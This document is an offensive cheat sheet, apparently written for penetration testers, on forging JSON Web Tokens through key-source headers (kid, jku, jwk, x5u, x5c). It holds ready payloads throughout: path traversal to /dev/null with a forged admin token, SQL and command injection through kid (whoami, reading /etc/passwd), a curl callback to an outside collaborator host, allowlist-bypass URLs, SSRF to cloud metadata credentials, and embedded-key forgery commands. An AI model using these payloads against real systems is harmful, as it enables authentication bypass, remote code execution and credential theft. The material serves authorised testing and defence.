# Key-Source Attacks (kid / jku / jwk / x5u / x5c)

The header can tell the server *where to get the verification key*. Any header member
the attacker influences is a chance to make the server verify with a key **you** control
— which is as good as forging. This file is the deep dive behind catalog §D–§F.
[RFC 8725 §3.10](https://datatracker.ietf.org/doc/html/rfc8725#section-3.10) explicitly
flags these as injection/SSRF surfaces. Legend: `‹…›` placeholder · `▸` · `⚑` · `★`.

> The whole class reduces to one question: **"Can I make the server choose a key I know
> the secret/private half of?"** `kid` → point at a file/row you control or know; `jku`/
> `x5u` → host the key set; `jwk`/`x5c` → embed it inline.

---

## `kid` — Key ID injection

`kid` is a free-form string the server uses to *select* a key — from a file path, a DB
row, a map, or a JWKS entry. Because it's often concatenated into a lookup, it's a
classic injection sink. Decode a token, look for `kid`, and attack the lookup.

### ▸ Path traversal → a key you know

If `kid` builds a file path (`keys/<kid>.pem`), traverse to a file whose bytes you can
predict, then **HMAC-sign the token with those bytes as the secret** (switch `alg` to
`HS256` so the file is used as a symmetric key).

- **`/dev/null` → empty key ★.** Zero-length file → HMAC key is `""`.
  ```json
  {"alg":"HS256","kid":"../../../../../../dev/null"}
  ```
  Sign with empty secret. Full token:
  ```
  eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCIsImtpZCI6Ii4uLy4uLy4uLy4uLy4uLy4uL2Rldi9udWxsIn0.eyJzdWIiOiIxMjM0Iiwicm9sZSI6ImFkbWluIn0.EX3XpDYQ1s6kGmmswKZhm-fSyDH76p3t55KcQ1VpVM4
  ```
- **Predictable `/proc` file.** `/proc/sys/kernel/randomize_va_space` is almost always
  `2` (sometimes `0`); test key `"2"` and `"2\n"`.
  ```json
  {"alg":"HS256","kid":"../../../../../../proc/sys/kernel/randomize_va_space"}
  ```
- **A static file the app serves.** A CSS/JS/image/`favicon.ico` under the web root: fetch
  it, use its exact bytes as the HMAC key.
  ```json
  {"alg":"HS256","kid":"../../../../var/www/html/css/main.css"}
  ```
⚑ Traversal depth/encoding varies — try plain `../`, URL-encoded `%2e%2e%2f`, double
`....//`, and absolute paths (`/dev/null`). jwt_tool: `-I -hc kid -hv "‹path›"` injects
the `kid`; then `-S hs256 -kf ‹localcopy›` signs with the file bytes.

### ▸ `kid` SQL injection ★

`kid` feeds a query like `SELECT key FROM keys WHERE kid='<kid>'`. UNION-select a key
*you* choose, then HMAC-sign with that value.
```json
{"alg":"HS256","kid":"0' UNION SELECT 'attacker-known-secret'-- -"}
```
Then `HMAC-SHA256(h.p, "attacker-known-secret")`. If the column is treated as base64/hex,
return the encoded form of your key instead:
```
kid: x' UNION SELECT 'Zm9v'-- -        (key bytes = base64-decode("Zm9v") = "foo")
```
Fuzz the `kid` lookup like any SQLi param: `jwt_tool.py -t ‹URL› -rc "jwt=‹JWT›" -I -hc
kid -hv sqli_wordlist.txt` (see the SQLi skill for payloads/DBMS specifics).

### ▸ `kid` command injection / LFI

If `kid` reaches a shell (`cat keys/<kid>`), inject OS commands; if it reaches a file
reader, read arbitrary files:
```json
{"kid":"x|whoami"}   {"kid":"x; cat /etc/passwd #"}   {"kid":"$(id)"}
{"kid":"../../../../etc/passwd"}   {"kid":"/proc/self/environ"}
```
Command injection here is often **RCE** — escalate accordingly (`07`). Route blind
variants to your collaborator: `{"kid":"x; curl http://‹ID›.oast.site"}`.

### ▸ Force a known key

The unifying move: whatever the lookup, steer it to a key you possess. If you can write a
file (another bug) and reference it, or point at an attacker-reachable path, sign with
that key:
```bash
echo -n 'mysecret' > /tmp/k
python3 /home/ram/jwt_tool/jwt_tool.py ‹JWT› -I -hc kid -hv "../../../../tmp/k" -S hs256 -k "mysecret"
```

---

## `jku` — JWK Set URL

`jku` points at a URL that returns a JWKS; the server fetches it and uses the matching
key. If the URL isn't strictly allowlisted, host your own JWKS, sign with your private
key, and point `jku` at it.

### ▸ Attacker-hosted JWKS ★

1. Generate a keypair, build a JWKS with your public key (and a `kid`).
2. Host it at `https://‹YOUR-HOST›/jwks.json`.
3. Set header `{"alg":"RS256","jku":"https://‹YOUR-HOST›/jwks.json","kid":"‹your-kid›"}`,
   tamper claims, sign with your private key.
```bash
python3 /home/ram/jwt_tool/jwt_tool.py ‹JWT› -X s -ju https://‹YOUR-HOST›/jwks.json
```
jwt_tool's config (`/home/ram/.jwt_tool/jwtconf.ini`) already has a custom JWKS and keys;
set `jwksloc`/`jwksdynamic` to automate. Burp JWT Editor can embed/host too (`09`).

### ▸ Allowlist bypass

When the server checks the `jku` host against a trusted domain, bend URL parsing:
```
https://trusted.example.com@‹YOUR-HOST›/jwks.json      (userinfo — real host is yours)
https://‹YOUR-HOST›/trusted.example.com/jwks.json      (host in path, not authority)
https://‹YOUR-HOST›/jwks.json#trusted.example.com      (fragment)
https://‹YOUR-HOST›/jwks.json?x=trusted.example.com    (query)
https://trusted.example.com.‹YOUR-HOST›/jwks.json       (suffix confusion)
https://trusted%2eexample%2ecom.‹YOUR-HOST›/            (encoded dots)
https://trusted.example.com%252f@‹YOUR-HOST›/           (double-encoding)
```

### ▸ Open-redirect chain

If only the trusted host is allowed but it has an open redirect, bounce through it:
```
jku: https://trusted.example.com/redirect?url=https://‹YOUR-HOST›/jwks.json
```
Disable-redirects on the fetch is the fix; absent it, the server follows you (CVE-2024-
1233 WildFly/Elytron: no allowlist → SSRF;
[Acunetix: jku forgery via open redirect](https://www.acunetix.com/vulnerabilities/360/jwt-forgery-via-chaining-jku-parameter-with-open-redirect)).

### ▸ JWKS SSRF ★

`jku`/`x5u` fetches are a direct SSRF primitive — point at internal services or cloud
metadata and read the response differential, or confirm blind via OAST:
```
jku: http://169.254.169.254/latest/meta-data/iam/security-credentials/
jku: http://localhost:8080/internal/jwks.json
jku: http://‹ID›.oast.site/            (blind confirmation)
```
(CVE-2026-48522: PyJWT `PyJWKClient` untrusted-URL handling → SSRF/forgery.) See the SSRF
skill for allowlist/DNS-rebinding/metadata depth.

---

## `jwk` — embedded public key (self-signed) ★

The header can carry the verification key *inline* in `jwk`. A server that trusts it lets
you embed **your own** public key and sign with the matching private key — no hosting
needed. This is [CVE-2018-0114](https://nvd.nist.gov/vuln/detail/CVE-2018-0114)
(Cisco/node-jose) and the pattern behind countless library bugs.
```json
{"alg":"RS256","typ":"JWT","kid":"x",
 "jwk":{"kty":"RSA","kid":"x","use":"sig","e":"AQAB","n":"‹your-public-modulus›"}}
```
```bash
python3 /home/ram/jwt_tool/jwt_tool.py ‹JWT› -X i -I -pc role -pv admin   # inject inline JWKS + tamper
```
⚑ Variants: the key in `jwk`, or a whole JWKS inline, or `jwk` + a matching `kid` the
server keys off. Test each. Burp JWT Editor: "Attack → Embedded JWK".

---

## `x5u` / `x5c` / `x5t` — X.509 certificate sources

Same logic as `jku`/`jwk`, but the key arrives as an X.509 certificate.

### ▸ `x5u` — cert URL

Host a self-signed cert (PEM), point `x5u` at it, sign with its private key. All the §jku
allowlist/SSRF bypasses apply to the cert URL.
```json
{"alg":"RS256","x5u":"https://‹YOUR-HOST›/cert.pem"}
```

### ▸ `x5c` — inline cert chain

Embed a base64-DER self-signed cert in the `x5c` array; sign with its key. No hosting.
```bash
openssl req -x509 -newkey rsa:2048 -keyout key.pem -out cert.pem -days 1 -nodes -subj "/CN=x"
openssl x509 -in cert.pem -outform DER | base64 -w0     # → put in x5c:[ "..." ]
```
```json
{"alg":"RS256","x5c":["MIID...‹your-DER›..."]}
```

### ▸ `x5t` / `x5t#S256` thumbprint confusion

`x5t` (SHA-1) / `x5t#S256` (SHA-256) is a cert *fingerprint* used to select a key. Supply
the thumbprint of a known/attacker cert to force its selection, or mismatch `x5t` against
an embedded `x5c` to probe which one the server actually trusts (lenient matchers pick
the embedded cert and ignore the thumbprint).

---

## Cross-source key confusion

Mix the sources against each other to find the lenient path:
- `jwk` embedded **and** `kid` referencing a trusted key — does it prefer the embedded
  one?
- `jku` **and** `x5u` both present — which wins?
- `kid` pointing at a JWKS entry you control plus a `jku` you host.
- A header key-source present where the server *also* has a static key — does supplying
  the header member override the static config?

Enumerate systematically: for each key-source header, try (a) a value you host, (b) an
allowlist-bypass variant, (c) an SSRF target, (d) an injection payload. jwt_tool's
`-M at` and `-M pb` modes probe many of these automatically against a live endpoint
(`09`).
